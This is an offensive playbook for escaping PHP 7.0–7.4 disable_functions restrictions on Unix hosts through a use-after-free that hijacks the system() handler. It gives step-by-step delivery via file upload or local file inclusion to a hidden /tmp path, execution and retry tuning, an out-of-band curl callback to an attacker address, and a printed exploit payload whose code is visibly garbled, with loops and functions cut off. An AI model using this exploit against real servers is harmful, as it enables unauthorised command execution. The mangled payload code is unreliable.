# Field Playbook: PHP `disable_functions` Bypass via UAF (7.0–7.4, *nix)

## Technique: Use-after-free in exception backtrace to overwrite an internal function handler

**When to use:** Target host runs PHP 7.0–7.4 on a Unix-like OS, outbound command execution is blocked by `disable_functions`/`safe_mode`, and you have the ability to upload or inject a PHP file that gets executed by the web server or CLI (file upload, LFI, RCE primitive, or write access to a web-reachable path).

### Preconditions

| Requirement | Detail |
|---|---|
| PHP version | 7.0, 7.1, 7.2, 7.3, 7.4 (any minor). 5.x and 8.x are not affected by this technique. |
| OS | Unix-like only. The PoC aborts on Windows (`PHP_OS` contains `WIN`). |
| Built with | Any standard build; no special extensions required. Reliability depends on memory layout and allocator state. |
| Privileges | Ability to execute a PHP script as the web-server user or CLI user. |
| Hardening | `disable_functions` (or `suhosin.executor.func.blacklist`) listing `system`, `exec`, `shell_exec`, `passthru`, `popen`, `proc_open`, `pcntl_exec`. If those are *not* disabled, skip this path and use them directly. |
| Patch state | Later vendor package builds (e.g. backported allocator/GC changes) may break the layout assumptions; treat failure as environmental, not as a wrong technique. |

### Actions

1. **Confirm the target interpreter and its execution restrictions.**

   ```bash
   php -v
   php -i | grep -E 'disable_functions|suhosin.executor.func.blacklist|open_basedir|safe_mode'
   php -r 'var_dump(PHP_VERSION, PHP_OS, PHP_INT_SIZE, ini_get("disable_functions"), ini_get("open_basedir"));'
   ```

   Record: exact version string, `PHP_OS`, `PHP_INT_SIZE` (must be 8 for the pointer arithmetic below), the disabled function list, and `open_basedir`.

2. **Confirm you can execute PHP code as a target identity.**

   ```bash
   id
   php -r 'echo PHP_USER,"/",PHP_GROUP,"\n";'
   php -r 'echo getcwd(),"\n";'
   ```

   If the web server executes the script, compare its identity by reading `$_SERVER['USER']` or `posix_geteuid()` from inside the web-reachable script rather than from the CLI shell.

3. **Verify a reachable execution path for the payload.**

   | Primitive | Action |
   |---|---|
   | File upload | Upload the PoC to a web-reachable directory and request it over HTTP. |
   | Local file inclusion | Drop the PoC into any directory readable by the target, then include it via `?page=../../tmp/poc.php`. |
   | RCE primitive | Pipe the PoC into the interpreter: `php` reads the script from stdin when no file is given. |
   | Write access | Write the file with the identity the web server uses, then request it. |

4. **Place the payload** at a path the target process can read and execute, e.g. `/tmp/.p.php`, and keep the interpreter's `open_basedir` in mind: if `open_basedir` is set, `include` it from a page inside the allowed tree instead of executing it directly.

5. **Execute the payload.** It self-checks the UAF, leaks a binary base, resolves `zif_system`, then triggers command execution.

   ```bash
   php /tmp/.p.php
   php -d disable_functions= /tmp/.p.php
   ```

   From a web shell:

   ```bash
   # request the uploaded script
   curl -s 'http://TARGET/tmp/.p.php' -o /dev/null -w '%{http_code}\n'
   ```

6. **If the UAF check fails**, the payload dies with `UAF failed`. Increase the allocation count to stabilize the freed-slot reuse, then retry:

   ```bash
   sed -i 's/^\$n_alloc = 10;/\$n_alloc = 20;/' /tmp/.p.php
   php /tmp/.p.php
   ```

   Increment in steps (20, 40, 80) and re-run until the length check passes.

7. **If base resolution fails** (`Couldn't determine binary base address` / `Couldn't parse ELF header` / `Couldn't get basic_functions address`), the process image differs from the assumption (PIE relocation, hardened build, unusual build flags). Confirm the failure string, and move to an alternative bypass rather than retrying blindly.

8. **Confirm command execution out-of-band** once the payload reports success — issue a callback or write to a known file, then check from your shell:

   ```bash
   curl -s http://YOUR_IP:PORT/ -o /dev/null -w '%{http_code}\n'
   ls -l /tmp/pwned && cat /tmp/pwned
   ```

### Payload

```php
a);
$backtrace = (new Exception)->getTrace(); # ;)
if(!isset($backtrace[1]['args'])) { # PHP >= 7.4
$backtrace = debug_backtrace();
}
}
}

class Helper {
public $a, $b, $c, $d;
}

function str2ptr(&$str, $p = 0, $s = 8) {
$address = 0;
for($j = $s-1; $j >= 0; $j--) {
$address >= 8;
}
return $out;
}

function write(&$str, $p, $v, $n = 8) {
$i = 0;
for($i = 0; $i >= 8;
}
}

function leak($addr, $p = 0, $s = 8) {
global $abc, $helper;
write($abc, 0x68, $addr + $p - 0x10);
$leak = strlen($helper->a);
if($s != 8) { $leak %= 2 0 && $leak - $base 0 && $leak - $base a = $arg;
}

if(stristr(PHP_OS, 'WIN')) {
die('This PoC is for *nix systems only.');
}

$n_alloc = 10; # increase this value if UAF fails
$contiguous = [];
for($i = 0; $i b = function ($x) { };

if(strlen($abc) == 79 || strlen($abc) == 0) {
die("UAF failed");
}

# leaks
$closure_handlers = str2ptr($abc, 0);
$php_heap = str2ptr($abc, 0x58);
$abc_addr = $php_heap - 0xc8;

# fake value
write($abc, 0x60, 2);
write($abc, 0x70, 6);

# fake reference
write($abc, 0x10, $abc_addr + 0x60);
write($abc, 0x18, 0xa);

$closure_obj = str2ptr($abc, 0x20);

$binary_leak = leak($closure_handlers, 8);
if(!($base = get_binary_base($binary_leak))) {
die("Couldn't determine binary base address");
}

if(!($elf = parse_elf($base))) {
die("Couldn't parse ELF header");
}

if(!($basic_funcs = get_basic_funcs($base, $elf))) {
die("Couldn't get basic_functions address");
}

if(!($zif_system = get_system($basic_funcs))) {
die("Couldn't get zif_system address");
}

# fake closure object
$fake_obj_offset = 0xd0;
for($i = 0; $i b)($cmd);
exit();
}
```

### Notes and interpretation

| Message | Meaning | Next step |
|---|---|---|
| `This PoC is for *nix systems only.` | Target OS is Windows | Stop; use a Windows-specific bypass path. |
| `UAF failed` | Freed-slot reuse did not land on the expected object | Raise `$n_alloc`, re-run, retry on a clean request (no prior request state in the same worker). |
| `Couldn't determine binary base address` | Pointer leak did not map to a loaded object base | Verify PIE/hardening; try a different bypass. |
| `Couldn't parse ELF header` | Leaked address is not an ELF base | Same as above. |
| `Couldn't get basic_functions address` | Symbol/structure offset mismatch in this build | Treat build as incompatible; pivot. |
| `Couldn't get zif_system address` | Internal handler table layout differs | Pivot. |

### Scope and safety

- The payload executes an arbitrary command string as the PHP process owner. Keep commands limited to proof-of-execution (`id`, `whoami`) during validation.
- Do not run the payload through a shared host's PHP-FPM pool without consent: a crash in a worker can take down unrelated tenants on the same pool.
- UAF exploitation writes to heap memory; a failed attempt may segfault the worker. Expect occasional 502s in the target application while testing.

### Defensive checks (for validation of the finding)

```bash
php -i | grep -E '^disable_functions|open_basedir'
php -r 'var_dump(function_exists("system"), function_exists("exec"), function_exists("shell_exec"), function_exists("passthru"), function_exists("popen"), function_exists("proc_open"));'
```

Findings are reportable when `system`/`exec`/`shell_exec`/`passthru`/`proc_open` are absent from the function table but an unpatched PHP 7.0–7.4 *nix* build is running: the environment is not actually protected against command execution.
